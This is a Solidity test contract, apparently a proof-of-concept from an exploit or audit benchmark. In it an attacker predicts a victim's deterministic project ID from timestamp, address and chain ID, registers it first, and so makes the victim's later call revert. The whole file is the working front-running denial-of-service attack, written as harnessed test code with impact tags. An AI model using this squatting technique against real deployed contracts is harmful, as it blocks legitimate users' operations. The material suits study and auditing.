// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_334_L11_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_specific_timing", 1);
        _impact("dos_blocked", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xA77AC);
        _attacker(attacker);
        _victim(victim);

        // Legitimate operation before attack: victim creates a distinct project.
        bytes32 projectIdA = keccak256("victim-project-A");
        bytes memory beforeData = abi.encodeWithSignature(
            "createProjectIDAndProposalRequest(bytes32,string,string)",
            projectIdA, "base64A", "urlA"
        );
        vm.warp(1000);
        vm.prank(victim);
        bool okBefore = _probe("victimCreateProject", address(blueprint), beforeData);
        assertTrue(okBefore, "before should succeed");

        // Attacker pre-claims the victim's deterministic future projectId (squatting).
        uint256 futureTs = 2000;
        bytes32 predicted = keccak256(abi.encodePacked(futureTs, victim, block.chainid));
        vm.warp(futureTs - 1);
        vm.prank(attacker);
        blueprint.createProjectIDAndProposalRequest(predicted, "x", "urlx");

        // Fresh legitimate operation after attack: victim's call collides and reverts.
        bytes memory afterData = abi.encodeWithSignature(
            "createProjectIDAndProposalRequest(bytes32,string,string)",
            predicted, "base64B", "urlB"
        );
        vm.warp(futureTs);
        vm.prank(victim);
        bool okAfter = _probe("victimCreateProject", address(blueprint), afterData);
        assertFalse(okAfter, "after should revert");
    }
}

